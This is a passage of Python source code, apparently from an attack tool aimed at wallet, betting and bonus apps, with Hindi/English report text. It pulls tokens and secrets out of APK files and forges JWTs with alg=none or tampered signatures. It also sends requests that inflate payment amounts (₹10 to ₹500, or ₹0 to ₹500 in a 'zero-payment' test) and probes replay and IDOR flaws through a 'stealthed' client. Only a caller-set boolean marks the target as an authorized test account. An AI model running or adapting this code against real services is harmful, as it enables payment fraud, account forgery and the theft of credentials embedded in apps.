    for url in urls:
        low = url.lower()
        if not _url_allowed(url):
            continue
        if any(seg in low for seg in ("wallet", "withdraw", "balance", "deposit", "claim", "bonus", "login", "auth")):
            if url not in endpoints:
                endpoints.append(_prefer_https_url(url))
    endpoints = sanitize_discovered_endpoints(endpoints)
    endpoints.sort(
        key=lambda u: (
            1 if _host_placeholder_penalty(urlparse(u).hostname or "") else 0,
            _rank_endpoint(u),
            _host_placeholder_penalty(urlparse(u).hostname or ""),
            len(u),
        )
    )
    endpoints = endpoints[:25]

    raw_tokens: list[str] = []
    for match in JWT_RE.findall(text):
        if _plausible_token(match) and match not in raw_tokens:
            raw_tokens.append(match)
    for match in BEARER_TOKEN_RE.findall(text):
        if _plausible_token(match) and match not in raw_tokens:
            raw_tokens.append(match)
    for match in TOKEN_ASSIGN_RE.findall(text):
        if _plausible_token(match) and match not in raw_tokens:
            raw_tokens.append(match)
        if len(raw_tokens) >= 5:
            break

    # v6.4.0 - deep secret / JWT / HMAC-salt miner (additive; masked output).
    try:
        secret_report = mine_apk_secrets(apk_bytes, filename)
    except Exception as exc:
        secret_report = {
            "ok": False,
            "miner": "deep-apk-secret-miner-v6.4.0",
            "secrets": [],
            "counts": {"total": 0},
            "auto_test_token": "",
            "staging_urls": [],
            "mutation_endpoints": [],
            "error": type(exc).__name__,
        }
    auto_secret_token = str(secret_report.get("auto_test_token") or "")
    if auto_secret_token and auto_secret_token not in raw_tokens:
        raw_tokens.insert(0, auto_secret_token)
    for entry in secret_report.get("secrets") or []:
        if entry.get("auto_fillable") and len(raw_tokens) >= 8:
            break

    return {
        "filename": filename or "uploaded_target.apk",
        "sha256": hashlib.sha256(apk_bytes).hexdigest(),
        "size_mb": round(len(apk_bytes) / (1024 * 1024), 2),
        "origins": origins[:3],
        "routes": sanitize_discovered_endpoints(routes[:30]),
        "endpoints": endpoints,
        "raw_tokens": raw_tokens[:8],
        "client_exposure": _apk_client_exposure(text),
        "apk_extracted_secrets": (secret_report.get("secrets") or [])[:40],
        "apk_secret_counts": secret_report.get("counts") or {"total": 0},
        "apk_secret_members_scanned": secret_report.get("members_scanned") or 0,
        "staging_urls": (secret_report.get("staging_urls") or [])[:10],
        "miner_mutation_endpoints": (secret_report.get("mutation_endpoints") or [])[:15],
        "auto_test_token": auto_secret_token,
        "apk_secret_miner": "deep-apk-secret-miner-v6.4.0",
    }


def extract_apk_api_surface(apk_bytes: bytes, filename: str = "") -> dict:
    """Client-safe APK surface preview - only one selectable token is exposed."""
    raw = _extract_apk_surface_raw(apk_bytes, filename)
    tokens = raw.pop("raw_tokens", [])
    auto_token = str(raw.pop("auto_test_token", "") or "")
    if not auto_token and tokens:
        auto_token = tokens[0]
    # v6.4.0 - deep miner: every secret stays masked; only the selected
    # auto-fill token is returned so the authorized client UI can fill it.
    secrets = raw.get("apk_extracted_secrets") or []
    raw["tokens_masked"] = [mask_token(t) for t in tokens][:8]
    raw["auto_token_available"] = bool(auto_token or tokens)
    raw["auto_test_token"] = auto_token
    raw["auto_test_token_masked"] = mask_token(auto_token)
    raw["apk_extracted_secrets"] = secrets[:40]
    raw["secret_count"] = int((raw.get("apk_secret_counts") or {}).get("total") or 0)
    raw["next_step"] = (
        "Deep APK miner ne token/secret nikaale hain; `auto_test_token` se test token 1 tap me auto-fill hota hai."
        if auto_token
        else (
            "APK me masked secrets mile hain; full value select karne ke liye Token Miner dobara chalao."
            if secrets
            else "APK me hardcoded token nahi mila; test ID ka bearer token paste ya Live VPN se capture karo."
        )
    )
    return raw


def _b64url_encode(raw: bytes) -> str:
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode("ascii")


def _craft_alg_none(token: str) -> str | None:
    parts = (token or "").split(".")
    if len(parts) != 3:
        return None
    header = _b64url_encode(json.dumps({"alg": "none", "typ": "JWT"}, separators=(",", ":")).encode())
    return f"{header}.{parts[1]}."


def _craft_bad_signature(token: str) -> str | None:
    parts = (token or "").split(".")
    if len(parts) != 3:
        return None
    sig = parts[2] or "A"
    flipped = "A" if sig[-1] != "A" else "B"
    return f"{parts[0]}.{parts[1]}.{sig[:-1]}{flipped}"


async def _token_probe(
    client: httpx.AsyncClient,
    method: str,
    url: str,
    token: str,
    payload: dict,
    label: str,
) -> dict:
    try:
        resp = await client.request(
            method,
            url,
            headers=_headers(token, authorized=True),
            json=payload,
        )
        return {
            "label": label,
            "status": resp.status_code,
            "accepted": 200 <= resp.status_code < 300,
            "body_preview": _redact_text(resp.text, 200),
        }
    except Exception as exc:
        return {
            "label": label,
            "status": 0,
            "accepted": False,
            "error": type(exc).__name__,
        }


def _fallback_all_in_one_proof(amount_result: dict, token_check: dict) -> dict:
    base = _fallback_proof(
        amount_result.get("verdict") or "PROTECTED_REJECTED",
        amount_result.get("before_balance"),
        amount_result.get("after_balance"),
        float(amount_result.get("original_amount") or 10),
        float(amount_result.get("tampered_amount") or 500),
        int((amount_result.get("tampered_request") or {}).get("status") or 0),
    )
    alg = token_check.get("alg_none") or {}
    bad = token_check.get("tampered_signature") or {}
    stripped = token_check.get("stripped_auth") or {}
    token_hi = (
        f"Token tamper: bina auth -> HTTP {stripped.get('status')}, "
        f"alg=none -> {('HTTP ' + str(alg.get('status'))) if not alg.get('skipped') else 'skipped (extra credit avoided)'}, "
        f"signature tamper -> {('HTTP ' + str(bad.get('status'))) if not bad.get('skipped') else 'skipped'}."
    )
    token_en = (
        f"Token tamper: stripped auth -> HTTP {stripped.get('status')}, "
        f"alg=none -> {('HTTP ' + str(alg.get('status'))) if not alg.get('skipped') else 'skipped (extra credit avoided)'}, "
        f"signature tamper -> {('HTTP ' + str(bad.get('status'))) if not bad.get('skipped') else 'skipped'}."
    )
    out = dict(base)
    out["proof_summary_hi"] = (base["proof_summary_hi"] + " " + token_hi)[:1200]
    out["proof_summary_en"] = (base["proof_summary_en"] + " " + token_en)[:1200]
    if token_check.get("jwt_present"):
        out["headline_hi"] = "Token tampering + ₹10 → ₹500 amount tampering proof complete."
        out["headline_en"] = "Token tampering + ₹10 → ₹500 amount tampering proof complete."
    return out


def _amount_capability_matrix(amount_result: dict, token_check: dict | None = None) -> dict:
    green: list[dict] = []
    red: list[dict] = []
    verdict = amount_result.get("verdict")
    main_status = (amount_result.get("tampered_request") or {}).get("status")
    if verdict == "VULNERABLE_AMOUNT_CREDITED":
        green.append({
            "id": "amount_tamper",
            "capability": f"Amount {amount_result.get('original_amount')} -> {amount_result.get('tampered_amount')} credited",
            "endpoint": amount_result.get("target_url"),
            "http_status": main_status,
            "before": amount_result.get("before_balance"),
            "after": amount_result.get("after_balance"),
            "evidence": f"balance diff {amount_result.get('diff_balance')}",
        })
    elif verdict == "PARTIAL_OR_UNVALIDATED_2XX":
        green.append({
            "id": "amount_unvalidated_2xx",
            "capability": "Tampered amount accepted as 2xx without rejection",
            "endpoint": amount_result.get("target_url"),
            "http_status": main_status,
            "before": amount_result.get("before_balance"),
            "after": amount_result.get("after_balance"),
            "evidence": "balance unchanged but payload not rejected",
        })
    else:
        red.append({
            "id": "amount_tamper",
            "capability": "Amount tampering",
            "endpoint": amount_result.get("target_url"),
            "http_status": main_status,
            "reason": "server rejected tampered amount",
        })
    check = token_check or {}
    if (check.get("alg_none") or {}).get("accepted"):
        green.append({
            "id": "jwt_alg_none", "capability": "JWT alg=none accepted",
            "endpoint": amount_result.get("target_url"),
            "http_status": (check.get("alg_none") or {}).get("status"),
            "before": "signed token", "after": "unsigned token accepted", "evidence": "alg=none",
        })
    elif not (check.get("alg_none") or {}).get("skipped"):
        red.append({
            "id": "jwt_alg_none", "capability": "JWT alg=none",
            "endpoint": amount_result.get("target_url"),
            "http_status": (check.get("alg_none") or {}).get("status"),
            "reason": "unsigned token rejected",
        })
    if (check.get("tampered_signature") or {}).get("accepted"):
        green.append({
            "id": "jwt_bad_signature", "capability": "JWT signature not verified",
            "endpoint": amount_result.get("target_url"),
            "http_status": (check.get("tampered_signature") or {}).get("status"),
            "before": "valid signature", "after": "tampered signature accepted", "evidence": "bad signature",
        })
    elif not (check.get("tampered_signature") or {}).get("skipped"):
        red.append({
            "id": "jwt_bad_signature", "capability": "JWT signature verification",
            "endpoint": amount_result.get("target_url"),
            "http_status": (check.get("tampered_signature") or {}).get("status"),
            "reason": "tampered signature rejected",
        })
    return {
        "manageable_vulnerable": green,
        "blocked_protected": red,
        "green_count": len(green),
        "red_count": len(red),
    }


def _scenario_only_result(
    panel: dict,
    target_url: str,
    original_amount: float,
    tampered_amount: float,
    scenario_type: str,
) -> dict:
    matrix = panel.get("capability_matrix") or {}
    green = matrix.get("manageable_vulnerable") or []
    findings: list[dict] = []
    for entry in green:
        findings.append(
            _finding(
                f"VULNERABLE: {entry.get('capability')}",
                f"VULNERABLE: {entry.get('capability')}",
                "Critical" if entry.get("id") in ("admin_access", "role_escalation", "voucher_replay") else "High",
                str(entry.get("endpoint") or target_url),
                str(entry.get("evidence") or entry.get("http_status") or ""),
                "The authorized test ID could perform an action the server should have blocked.",
                "Authorized test ID par woh action ho gaya jo server ko block karna chahiye tha.",
                panel.get("server_fix_en") or "Enforce server-side authorization and ledger validation.",
                category="FinTech & Business Logic",
            )
        )
    return {
        "ok": True,
        "run_id": uuid.uuid4().hex,
        "all_in_one": True,
        "scenario_type": scenario_type,
        "authorized_test_account": True,
        "target_url": target_url or panel.get("target_origin") or "",
        "balance_check_url": "",
        "method": "POST",
        "original_amount": original_amount,
        "tampered_amount": tampered_amount,
        "token_masked": panel.get("token_masked") or "",
        "before_balance": panel.get("balance_before"),
        "after_balance": panel.get("balance_after"),
        "final_balance": panel.get("balance_after"),
        "diff_balance": panel.get("balance_diff"),
        "verdict": "PARTIAL_OR_UNVALIDATED_2XX" if green else "PROTECTED_REJECTED",
        "verdict_label_hi": (
            "VULNERABLE - scenario test ID par accept hua"
            if green
            else "PROTECTED - server ne scenario block kiya"
        ),
        "verdict_label_en": (
            "VULNERABLE - scenario accepted on the test ID"
            if green
            else "PROTECTED - server blocked the scenario"
        ),
        "headline_hi": panel.get("summary_hi"),
        "headline_en": panel.get("summary_en"),
        "proof_summary_hi": panel.get("summary_hi"),
        "proof_summary_en": panel.get("summary_en"),
        "next_actions": [panel.get("server_fix_en") or ""],
        "engine": "rule-based (scenario matrix)",
        "server_fix": panel.get("server_fix_en") or "",
        "payload_fields_changed": 0,
        "payload_keys": [],
        "tampered_request": {
            "method": "POST",
            "url": target_url,
            "status": (green[0].get("http_status") if green else 0),
            "body_preview": "",
            "error": "",
            "confirms_tampered_amount": bool(green),
        },
        "before_read": {},
        "after_read": {},
        "final_read": {},
        "balance_attempts": [],
        "unauth_check": {
            "method": "POST",
            "url": target_url,
            "status": 0,
            "accepted_without_auth": False,
            "body_preview": "",
        },
        "replay_check": {
            "status": 0,
            "accepted": False,
            "guard_present": False,
            "credited_again": False,
            "balance_after_replay": None,
            "skipped_due_to_credit": True,
            "body_preview": "",
        },
        "idor_check": {
            "applicable": False,
            "status": 0,
            "accepted_dummy_user": False,
            "body_preview": "",
        },
        "token_tamper_check": {
            "jwt_present": False,
            "token_source": "scenario",
            "stripped_auth": {"status": 0, "accepted": False},
            "session_replay": {},
        },
        "token_verdict": "TOKEN_NOT_TESTED",
        "duplicate_claim_check": {},
        "generated_admin_panel": panel,
        "capability_matrix": matrix,
        "apk_extraction": {},
        "findings": findings,
        "safety": {
            "authorized_test_account_required": True,
            "third_party_accounts_modified": False,
            "raw_token_stored": False,
        },
    }


async def run_all_in_one_tamper_poc(
    apk_bytes: bytes | None = None,
    target_url: str = "",
    balance_check_url: str = "",
    auth_token: str = "",
    original_amount: float = 10,
    tampered_amount: float = 500,
    sample_payload: dict | None = None,
    authorized_test_account: bool = False,
    api_keys: list[str] | None = None,
    model: str = "",
    method: str = "POST",
    filename: str = "",
    scenario_type: str = "full_capability_matrix",
    discovered_endpoints: list[str] | None = None,
) -> dict:
    """APK extraction + token tampering + amount tampering + replay + IDOR proof.

    Requires explicit `authorized_test_account=True`. Only one amount request
    (plus guarded control probes) is sent, and every token stays masked in the
    returned proof.
    """
    if authorized_test_account is not True:
        raise ValueError("Explicit authorized_test_account=True confirmation is required")

    target_url = _flexible_url(target_url)
    balance_check_url = _flexible_url(balance_check_url) if balance_check_url else ""
    discovered_endpoints = sanitize_discovered_endpoints(
        list(discovered_endpoints or []), target_url
    )

    apk_surface: dict = {}
    raw_tokens: list[str] = []
    if apk_bytes:
        raw_surface = _extract_apk_surface_raw(apk_bytes, filename)
        raw_tokens = raw_surface.pop("raw_tokens", [])
        apk_surface = raw_surface
        apk_surface["tokens_masked"] = [mask_token(t) for t in raw_tokens]
        apk_surface["auto_token_available"] = bool(raw_tokens)
        if not target_url and raw_surface.get("endpoints"):
            target_url = raw_surface["endpoints"][0]
        if not target_url and raw_surface.get("origins"):
            target_url = raw_surface["origins"][0]
        if not balance_check_url:
            target_host = (urlparse(target_url).hostname or "").lower()
            for endpoint in raw_surface.get("endpoints") or []:
                if not any(hint in endpoint.lower() for hint in BALANCE_HINTS):
                    continue
                host = (urlparse(endpoint).hostname or "").lower()
                if target_host and host != target_host:
                    continue
                if _host_placeholder_penalty(host):
                    continue
                balance_check_url = endpoint
                break

    token_source = "user"
    if not auth_token and raw_tokens:
        auth_token = raw_tokens[0]
        token_source = "apk_extracted"
    if not target_url:
        raise ValueError("target_url is required (no backend endpoint could be extracted from the APK)")

    scenario_key = (scenario_type or "full_capability_matrix").strip().lower()
    scenario_map = {
        "game_result_tamper": ["game"],
        "voucher_bonus_tamper": ["voucher"],
        "admin_privilege_check": ["admin"],
    }
    if scenario_key in scenario_map:
        panel = await build_dynamic_target_admin_panel(
            target_url=target_url,
            balance_check_url=balance_check_url,
            auth_token=auth_token,
            discovered_endpoints=list(apk_surface.get("endpoints") or [])
            + list(discovered_endpoints or []),
            authorized_test_account=True,
            scenario_filters=scenario_map[scenario_key],
            include_balance_actions=False,
        )
        return _scenario_only_result(
            panel, target_url, float(original_amount), float(tampered_amount), scenario_key
        )

    amount_result = await run_authorized_amount_tamper_poc(
        target_url=target_url,
        balance_check_url=balance_check_url,
        method=method,
        auth_token=auth_token,
        original_amount=original_amount,
        tampered_amount=tampered_amount,
        sample_payload=sample_payload,
        authorized_test_account=True,
        api_keys=api_keys,
        model=model,
    )

    payload = copy.deepcopy(sample_payload) if isinstance(sample_payload, dict) and sample_payload else {}
    if not payload:
        payload = {"amount": original_amount}
    if _replace_money_fields(payload, float(original_amount), float(tampered_amount)) == 0:
        payload["amount"] = tampered_amount

    token_check: dict = {
        "jwt_present": _jwt_shape(auth_token),
        "token_source": token_source if auth_token else "none",
        "token_masked": mask_token(auth_token),
        "stripped_auth": {
            "status": (amount_result.get("unauth_check") or {}).get("status"),
            "accepted": bool((amount_result.get("unauth_check") or {}).get("accepted_without_auth")),
        },
        "session_replay": amount_result.get("replay_check"),
    }
    guard = amount_result.get("verdict") != "VULNERABLE_AMOUNT_CREDITED"
    skip_reason = "amount already credited; extra credit avoided"
    if auth_token:
        timeout = httpx.Timeout(20.0, connect=8.0)
        async with create_stealthed_async_client(timeout=timeout, follow_redirects=False) as client:
            if token_check["jwt_present"]:
                if guard:
                    token_check["alg_none"] = await _token_probe(
                        client, method, target_url, _craft_alg_none(auth_token) or auth_token,
                        payload, "alg_none",
                    )
                    token_check["tampered_signature"] = await _token_probe(
                        client, method, target_url, _craft_bad_signature(auth_token) or auth_token,
                        payload, "tampered_signature",
                    )
                else:
                    token_check["alg_none"] = {
                        "label": "alg_none", "status": -1, "accepted": False,
                        "skipped": True, "reason": skip_reason,
                    }
                    token_check["tampered_signature"] = {
                        "label": "tampered_signature", "status": -1, "accepted": False,
                        "skipped": True, "reason": skip_reason,
                    }
            else:
                token_check["alg_none"] = {
                    "label": "alg_none", "status": -1, "accepted": False,
                    "skipped": True, "reason": "token is not a JWT",
                }
                token_check["tampered_signature"] = {
                    "label": "tampered_signature", "status": -1, "accepted": False,
                    "skipped": True, "reason": "token is not a JWT",
                }
    else:
        token_check["alg_none"] = {
            "label": "alg_none", "status": -1, "accepted": False,
            "skipped": True, "reason": "no token provided or extracted",
        }
        token_check["tampered_signature"] = {
            "label": "tampered_signature", "status": -1, "accepted": False,
            "skipped": True, "reason": "no token provided or extracted",
        }

    token_vulnerable = bool(
        token_check["stripped_auth"].get("accepted")
        or (token_check.get("alg_none") or {}).get("accepted")
        or (token_check.get("tampered_signature") or {}).get("accepted")
    )
    if token_vulnerable:
        token_verdict = "TOKEN_VULNERABLE"
    elif not auth_token:
        token_verdict = "TOKEN_NOT_TESTED"
    elif token_check["jwt_present"] and guard:
        token_verdict = "TOKEN_PROTECTED"
    elif token_check["jwt_present"] and not guard:
        token_verdict = "TOKEN_PARTIAL"
    else:
        token_verdict = "TOKEN_OPAQUE"

    # v6.3.0 - Zero-Payment (Rs.0 -> Rs.500) tamper proof. Reuses the amount
    # proof when it already credited, so the test wallet is never credited twice.
    if amount_result.get("verdict") != "VULNERABLE_AMOUNT_CREDITED":
        zero_payment = await run_zero_payment_tamper_proof(
            target_url=target_url,
            balance_check_url=balance_check_url,
            auth_token=auth_token,
            method=method,
            tampered_amount=float(tampered_amount),
            original_amount=0,
            sample_payload=sample_payload,
            authorized_test_account=True,
            client_exposure=apk_surface.get("client_exposure") or {},
        )
    else:
        z_head_en, z_head_hi, z_proof_en, z_proof_hi = _zero_payment_verdict_text(
            "VULNERABLE_ZERO_PAYMENT_CREDIT",
            amount_result.get("before_balance"),
            amount_result.get("after_balance"),
            amount_result.get("diff_balance"),
            float(tampered_amount),
            int((amount_result.get("tampered_request") or {}).get("status") or 0),
        )
        z_label_hi, z_label_en = ZERO_PAYMENT_VERDICT_LABELS["VULNERABLE_ZERO_PAYMENT_CREDIT"]
        zero_payment = {
            "ok": True,
            "engine": "zero-payment-tamper-proof-v6.3.0",
            "authorized_test_account": True,
            "target_url": target_url,
            "method": method,
            "tampered_amount": float(tampered_amount),
            "original_amount": 0,
            "amount_paid": 0,
            "before_balance": amount_result.get("before_balance"),
            "after_balance": amount_result.get("after_balance"),
            "diff_balance": amount_result.get("diff_balance"),
            "balance_diff": amount_result.get("diff_balance"),
            "verdict": "VULNERABLE_ZERO_PAYMENT_CREDIT",
            "verdict_label_en": z_label_en,
            "verdict_label_hi": z_label_hi,
            "headline_en": z_head_en,
            "headline_hi": z_head_hi,
            "proof_summary_en": z_proof_en,
            "proof_summary_hi": z_proof_hi,
            "reused_amount_proof": True,
            "variants": [
                {
                    "variant": "client_supplied_credit",
                    "status": (amount_result.get("tampered_request") or {}).get("status"),
                    "accepted": True,
                    "credited": True,
                    "balance_after": amount_result.get("after_balance"),
                    "balance_diff": amount_result.get("diff_balance"),
                    "skipped": False,
                }
            ],
            "findings": [],
            "next_actions": [
                "Credit wallets only from a server-verified payment ledger.",
                "Reject client-supplied amount/order_amount/wallet_credit fields.",
            ],
        }
    findings = list(amount_result.get("findings") or [])
    # Attach zero-payment findings (deduped by title).
    seen_titles = {str(f.get("title_en") or "") for f in findings}
    for entry in zero_payment.get("findings") or []:
        title = str(entry.get("title_en") or "")
        if title and title not in seen_titles:
            seen_titles.add(title)
            findings.append(entry)

    if (token_check.get("alg_none") or {}).get("accepted"):
        findings.append(
            _finding(
                "CRITICAL: JWT alg=none Token Accepted",
                "CRITICAL: JWT alg=none token accept ho gaya",
                "Critical",
                target_url,
                f"Unsigned alg=none token -> HTTP {(token_check.get('alg_none') or {}).get('status')}",
                "The server accepted an unsigned JWT, so an attacker can forge any identity or amount claim.",
                "Server ne unsigned JWT accept kar liya, jisse attacker koi bhi identity ya amount claim forge kar sakta hai.",
                "Reject alg=none, pin RS256/ES256 and verify the signature before reading any claim.",
                category="Auth, Session & Token Security",
            )
        )
    if (token_check.get("tampered_signature") or {}).get("accepted"):
        findings.append(
            _finding(
                "CRITICAL: JWT Signature Not Verified (Tampered Token Accepted)",
                "CRITICAL: JWT signature verify nahi hua (tampered token accept)",
                "Critical",
                target_url,
                f"Modified signature token -> HTTP {(token_check.get('tampered_signature') or {}).get('status')}",
                "A token with a modified signature was accepted, so claims are not cryptographically verified.",
                "Modified signature wala token accept hua, matlab claims cryptographically verify nahi ho rahe.",
                "Verify JWT signatures with a pinned key/algorithm and reject any decode-without-verify path.",
                category="Auth, Session & Token Security",
            )
        )
    if token_verdict == "TOKEN_PROTECTED":
        findings.append(
            _finding(
                "Token Tamper Probes Rejected (Stripped / alg=none / Bad Signature)",
                "Token tamper probes reject hue (stripped / alg=none / bad signature)",
                "Info",
                target_url,
                "All token tamper probes were rejected by the server.",
                "The server rejected stripped, unsigned and signature-tampered tokens.",
                "Server ne stripped, unsigned aur signature-tampered tokens reject kiye.",
                "Keep JWT verification and auth-gate regression tests in CI.",
                confidence="VERIFIED PROTECTED (100%)",
                category="Auth, Session & Token Security",
            )
        )

    fallback = _fallback_all_in_one_proof(amount_result, token_check)
    ai = await ai_tamper_proof(
        amount_result.get("verdict") or "PROTECTED_REJECTED",
        amount_result.get("before_balance"),
        amount_result.get("after_balance"),
        amount_result.get("diff_balance"),
        float(amount_result.get("original_amount") or original_amount),
        float(amount_result.get("tampered_amount") or tampered_amount),
        int((amount_result.get("tampered_request") or {}).get("status") or 0),
        amount_result.get("unauth_check") or {},
        amount_result.get("replay_check") or {},
        amount_result.get("idor_check") or {},
        api_keys=api_keys,
        model=model,
        extra_context=(
            "TOKEN_TAMPER_CHECK: "
            + json.dumps(
                {
                    "token_verdict": token_verdict,
                    "jwt_present": token_check.get("jwt_present"),
                    "stripped_auth": token_check.get("stripped_auth"),
                    "alg_none": {
                        k: (token_check.get("alg_none") or {}).get(k)
                        for k in ("status", "accepted", "skipped")
                    },
                    "tampered_signature": {
                        k: (token_check.get("tampered_signature") or {}).get(k)
                        for k in ("status", "accepted", "skipped")
                    },
                    "duplicate_replay": {
                        k: (amount_result.get("replay_check") or {}).get(k)
                        for k in ("status", "accepted", "guard_present", "credited_again", "skipped_due_to_credit")
                    },
                },
                ensure_ascii=False,
            )[:1200]
        ),
        fallback_override=fallback,
    )

    out = dict(amount_result)
    out.update(
        {
            "all_in_one": True,
            "apk_extraction": apk_surface,
            "token_tamper_check": token_check,
            "token_verdict": token_verdict,
            "zero_payment_proof": zero_payment,
            "zero_payment_verdict": zero_payment.get("verdict"),
            "duplicate_claim_check": amount_result.get("replay_check") or {},
            "headline_hi": ai.get("headline_hi"),
            "headline_en": ai.get("headline_en"),
            "proof_summary_hi": ai.get("proof_summary_hi"),
            "proof_summary_en": ai.get("proof_summary_en"),
            "engine": ai.get("engine"),
            "next_actions": ai.get("next_actions") or amount_result.get("next_actions"),
            "findings": findings,
            "scenario_type": scenario_key,
        }
    )
    if scenario_key in ("full_capability_matrix", "auto_admin_panel", "admin_panel"):
        panel = await build_dynamic_target_admin_panel(
            target_url=target_url,
            balance_check_url=balance_check_url,
            auth_token=auth_token,
            discovered_endpoints=list(apk_surface.get("endpoints") or [])
            + list(discovered_endpoints or []),
            authorized_test_account=True,
            scenario_filters=None,
            include_balance_actions=True,
        )
        out["generated_admin_panel"] = panel
        out["capability_matrix"] = panel["capability_matrix"]
        if panel.get("balance_after") is not None:
            out["after_balance"] = panel["balance_after"]
            out["final_balance"] = panel["balance_after"]
            if out.get("before_balance") is not None:
                out["diff_balance"] = panel["balance_after"] - out["before_balance"]
        out["proof_summary_hi"] = (
            str(out.get("proof_summary_hi") or "") + " " + str(panel.get("summary_hi") or "")
        )[:1400]
        out["proof_summary_en"] = (
            str(out.get("proof_summary_en") or "") + " " + str(panel.get("summary_en") or "")
        )[:1400]
        for entry in panel["capability_matrix"].get("manageable_vulnerable") or []:
            if str(entry.get("id", "")).startswith("add_"):
                out["findings"].append(
                    _finding(
                        f"VULNERABLE: {entry.get('capability')}",
                        f"VULNERABLE: {entry.get('capability')}",
                        "High",
                        str(entry.get("endpoint") or target_url),
                        str(entry.get("evidence") or entry.get("http_status") or ""),
                        "The authorized test ID accepted an extra balance credit.",
                        "Authorized test ID par extra balance credit accept hua.",
                        panel.get("server_fix_en") or "Validate amounts server-side.",
                        category="FinTech & Business Logic",
                    )
                )
    else:
        out["capability_matrix"] = _amount_capability_matrix(amount_result, token_check)
    return out


# ---------------------------------------------------------------------------
# v4.9.1 - smart SDK filter, auto-fill tamper config and safe pre-probe
# ---------------------------------------------------------------------------
AUTO_AMOUNT_KEYS = (
    "rechargeAmount",
    "orderAmount",
    "depositAmount",
    "bonus_amount",
    "win_amount",
    "amount",
    "money",
    "coins",
    "gold",
    "price",
    "credit",
    "value",
)
TRANSACTION_HINTS = (
    "recharge",
    "deposit",
    "createorder",
    "create-order",
    "order",
    "claim",
    "bonus",
    "withdraw",
    "payout",
    "bet",
    "spin",
    "credit",
    "pay",
    "wallet",
)
BALANCE_ROUTE_HINTS = ("balance", "userinfo", "user-info", "profile", "wallet")


EXTRA_NOISE_SUFFIXES = (
    "whatwg.org",
    "heycam.github.io",
    "github.io",
    "googlesource.com",
    "jsdelivr.net",
    "unpkg.com",
    "cdnjs.cloudflare.com",
    # v5.2.0 - WebGL/Chromium and Google Ads SDK noise (never a client backend).
    "khronos.org",
    "googlesyndication.com",
    "googleadservices.com",
    "admob.com",
)


def _is_noise_host(host: str) -> bool:
    h = (host or "").lower().rstrip(".")
    return any(
        h == suffix or h.endswith("." + suffix)
        for suffix in AUTO_EXTRACT_IGNORE_SUFFIXES + EXTRA_NOISE_SUFFIXES
    )


def _surface_url_allowed(url: str) -> bool:
    host = (urlparse(url).hostname or "").lower().rstrip(".")
    return bool(host) and _plausible_host(host) and not _is_noise_host(host)


def _money_marker(text: str) -> bool:
    low = (text or "").lower()
    return any(
        key in low
        for key in (
            '"amount"', '"balance"', '"wallet"', '"coins"', '"credit"',
            '"money"', '"gold"', '"bonus"', '"deposit"',
        )
    )


def _detect_amount_key(text: str) -> str:
    hay = (text or "")[:200_000]
    for key in AUTO_AMOUNT_KEYS:
        if re.search(rf"(?i)[\"']?{re.escape(key)}[\"']?\s*[:=]", hay):
            return key
    return ""


def _pick_endpoint(endpoints: list[str], hints: tuple[str, ...]) -> str:
    for hint in hints:
        for endpoint in endpoints:
            if hint in endpoint.lower():
                return endpoint
    return ""


async def safe_tamper_precheck(
    transaction_url: str,
    balance_url: str = "",
    token: str = "",
) -> dict:
    """Non-destructive OPTIONS/GET pre-check. Never sends a mutating request."""
    out: dict = {"checked": False, "risk_detected": False, "reasons": [], "probes": []}
    candidates = [u for u in (transaction_url, balance_url) if u]
    if not candidates:
        return out
    for candidate in candidates:
        allowed, _resolved, reason = is_public_target(_flexible_url(candidate))
        if not allowed:
            out["probes"].append({"url": candidate, "skipped": reason})
            return out

    out["checked"] = True
    timeout = httpx.Timeout(4.0, connect=3.0)
    async with create_stealthed_async_client(
        timeout=timeout,
        follow_redirects=False,
        headers=_headers("", authorized=False),
    ) as client:
        if transaction_url:
            for method in ("OPTIONS", "GET"):
                try:
                    resp = await client.request(method, _flexible_url(transaction_url))
                except Exception as exc:
                    out["probes"].append({"label": "transaction", "method": method, "error": type(exc).__name__})
                    continue
                acao = str(resp.headers.get("access-control-allow-origin") or "")
                out["probes"].append(
                    {
                        "label": "transaction",
                        "method": method,
                        "status": resp.status_code,
                        "cors_wildcard": acao.strip() == "*",
                        "auth_gate": resp.status_code in (401, 403),
                    }
                )
                if method == "OPTIONS" and acao.strip() == "*":
                    out["reasons"].append("cors_wildcard_on_payment_route")
                if method == "GET" and 200 <= resp.status_code < 300 and _money_marker(resp.text[:8000]):
                    out["reasons"].append("unauthenticated_payment_route_2xx")
        if balance_url:
            try:
                resp = await client.get(_flexible_url(balance_url))
                body = resp.text[:8000]
                balance = None
                try:
                    balance = _extract_balance(resp.json())
                except Exception:
                    balance = _regex_balance(body)
                out["probes"].append(
                    {
                        "label": "balance",
                        "method": "GET",
                        "status": resp.status_code,
                        "balance_found": balance is not None,
                        "auth_gate": resp.status_code in (401, 403),
                    }
                )
                if 200 <= resp.status_code < 300 and balance is not None:
                    out["reasons"].append("unauthenticated_balance_read")
            except Exception as exc:
                out["probes"].append({"label": "balance", "method": "GET", "error": type(exc).__name__})

    out["reasons"] = sorted(set(out["reasons"]))
    out["risk_detected"] = bool(out["reasons"])
    return out


async def build_auto_fill_tamper_config(
    urls: list[str] | None = None,
    text: str = "",
    endpoints: list[str] | None = None,
    origins: list[str] | None = None,
    run_precheck: bool = True,
    token: str = "",
) -> dict:
    """Return a ready-to-use tamper config for any website/APK scan response."""
    raw_urls = [str(u).strip() for u in (urls or []) if str(u).strip()]
    raw_urls = [u for u in raw_urls if len(u) <= 2000]

    origin_list: list[str] = []
    for raw in (origins or []):
        candidate = _flexible_url(str(raw))
        host = (urlparse(candidate).hostname or "").lower()
        if candidate and _plausible_host(host):
            origin_list.append(_prefer_https_url(candidate.rstrip("/")))
    if not origin_list:
        for entry in extract_backend_origins(raw_urls, limit=3):
            origin = _prefer_https_url(entry["origin"])
            if _surface_url_allowed(origin):
                origin_list.append(origin)
    origin_list = list(dict.fromkeys(origin_list))
    origin_list.sort(key=lambda o: _host_placeholder_penalty(urlparse(o).hostname or ""))

    endpoint_list: list[str] = []
    for raw in (endpoints or []):
        candidate = _flexible_url(str(raw))
        host = (urlparse(candidate).hostname or "").lower()
        if candidate and _plausible_host(host):
            endpoint_list.append(_prefer_https_url(candidate))
    for url in raw_urls:
        low = url.lower()
        if not any(hint in low for hint in TRANSACTION_HINTS + BALANCE_ROUTE_HINTS):
            continue
        if _surface_url_allowed(url):
            endpoint_list.append(_prefer_https_url(url))
    endpoint_list = list(dict.fromkeys(endpoint_list))
    endpoint_list.sort(
        key=lambda u: (
            1 if _host_placeholder_penalty(urlparse(u).hostname or "") else 0,
            _rank_endpoint(u),
            len(u),
        )
    )

